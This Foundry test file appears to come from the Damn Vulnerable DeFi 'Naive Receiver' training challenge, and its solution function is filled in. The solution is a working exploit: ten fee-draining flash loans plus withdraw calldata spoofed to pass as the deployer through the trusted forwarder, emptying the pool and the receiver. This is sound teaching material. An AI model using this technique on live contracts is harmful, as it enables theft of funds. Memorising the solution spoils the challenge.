// SPDX-License-Identifier: MIT
// Damn Vulnerable DeFi v4 (https://damnvulnerabledefi.xyz)
pragma solidity =0.8.25;

import {Test, console} from "forge-std/Test.sol";
import {NaiveReceiverPool, Multicall, WETH} from "../../src/naive-receiver/NaiveReceiverPool.sol";
import {FlashLoanReceiver} from "../../src/naive-receiver/FlashLoanReceiver.sol";
import {BasicForwarder} from "../../src/naive-receiver/BasicForwarder.sol";

contract NaiveReceiverChallenge is Test {
    address deployer = makeAddr("deployer");
    address recovery = makeAddr("recovery");
    address player;
    uint256 playerPk;

    uint256 constant WETH_IN_POOL = 1000e18;
    uint256 constant WETH_IN_RECEIVER = 10e18;

    NaiveReceiverPool pool;
    WETH weth;
    FlashLoanReceiver receiver;
    BasicForwarder forwarder;

    modifier checkSolvedByPlayer() {
        vm.startPrank(player, player);
        _;
        vm.stopPrank();
        _isSolved();
    }

    /**
     * SETS UP CHALLENGE - DO NOT TOUCH
     */
    function setUp() public {
        (player, playerPk) = makeAddrAndKey("player");
        startHoax(deployer);

        // Deploy WETH
        weth = new WETH();

        // Deploy forwarder
        forwarder = new BasicForwarder();

        // Deploy pool and fund with ETH
        pool = new NaiveReceiverPool{value: WETH_IN_POOL}(address(forwarder), payable(weth), deployer);

        // Deploy flashloan receiver contract and fund it with some initial WETH
        receiver = new FlashLoanReceiver(address(pool));
        weth.deposit{value: WETH_IN_RECEIVER}();
        weth.transfer(address(receiver), WETH_IN_RECEIVER);

        vm.stopPrank();
    }

    function test_assertInitialState() public {
        // Check initial balances
        assertEq(weth.balanceOf(address(pool)), WETH_IN_POOL);
        assertEq(weth.balanceOf(address(receiver)), WETH_IN_RECEIVER);

        // Check pool config
        assertEq(pool.maxFlashLoan(address(weth)), WETH_IN_POOL);
        assertEq(pool.flashFee(address(weth), 0), 1 ether);
        assertEq(pool.feeReceiver(), deployer);

        // Cannot call receiver
        vm.expectRevert(bytes4(hex"48f5c3ed"));
        receiver.onFlashLoan(
            deployer,
            address(weth), // token
            WETH_IN_RECEIVER, // amount
            1 ether, // fee
            bytes("") // data
        );
    }

    /**
     * CODE YOUR SOLUTION HERE
     */
    function test_naiveReceiver() public checkSolvedByPlayer {
        // the onFlashLoan function set the initiator as msg.sender and flashLoan function in receiver donot check if initiator is address(this) or "owner", so anybody can call flashloan and let the fee be deducted from receiver contract
        // multicall allowed anybody call all the function in the pool contract include the withdraw, and if clled by trusted forwarder, the last 20 bytes will be the msg.sender, so can make up the calldata to withdraw money from the address which deposited the pool

        // to drain all the money need to call 10 times flashloan und then withdraw all to recovery address
        
        
        // 1. make the calldata for multicall function

        // creat a bytes[] array with 11 index
        bytes[] memory dataForMulticall = new bytes[](11); 
        // 0-9 index is the flashloan call
        for (uint i = 0; i < 10; i++) {
            dataForMulticall[i] = abi.encodeWithSelector(
                pool.flashLoan.selector,
                address(receiver), 
                address(weth),
                0, // amount, doesn't matter, if we lend money also have to give back
                bytes("") // data
            );
        }
        // index 10 is the withdraw call
        // withdraw need to check _msg.sender, which the last 20 bytes is the msg.sender, so the msg.sender should be deplyer, because deployer depositede the pool, so have to add the address of deplyer to the end of the calldata
        // because it is use multicall, which use delegatecall, so it is called from the trusted forward contract, and require data.length >=20, so midified the calldata 
       
        bytes memory payload = abi.encodeWithSelector(
             pool.withdraw.selector,
            WETH_IN_POOL + WETH_IN_RECEIVER, // amount
            payable(recovery) // receiver
        );

        dataForMulticall[10] = abi.encodePacked(
            payload,
            deployer // add deployer address to the end of calldata
        );
        
        
        // 2. make the Multical calldata for forwarder contract's struct Request
        bytes memory multicallData = abi.encodeWithSelector(
            pool.multicall.selector,
            dataForMulticall 
        );

        // 3. make the request struct
        BasicForwarder.Request memory request = BasicForwarder.Request({
            from: player,
            target: address(pool),
            value: 0,
            gas: 1_500_000,
            nonce: forwarder.nonces(player),
            data: multicallData,
            deadline: block.timestamp + 1 days
        });

        // sign the request
        bytes32 structHash = forwarder.getDataHash(request);
        bytes32 digest = keccak256(abi.encodePacked("\x19\x01", forwarder.domainSeparator(), structHash));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(playerPk, digest);
        bytes memory signature = abi.encodePacked(r, s, v);
        // 4. execute the request
        (bool success) = forwarder.execute(request, signature);

               
    }

    /**
     * CHECKS SUCCESS CONDITIONS - DO NOT TOUCH
     */
    function _isSolved() private view {
        // Player must have executed two or less transactions
        assertLe(vm.getNonce(player), 2);

        // The flashloan receiver contract has been emptied
        assertEq(weth.balanceOf(address(receiver)), 0, "Unexpected balance in receiver contract");

        // Pool is empty too
        assertEq(weth.balanceOf(address(pool)), 0, "Unexpected balance in pool");

        // All funds sent to recovery account
        assertEq(weth.balanceOf(recovery), WETH_IN_POOL + WETH_IN_RECEIVER, "Not enough WETH in recovery account");
    }
}
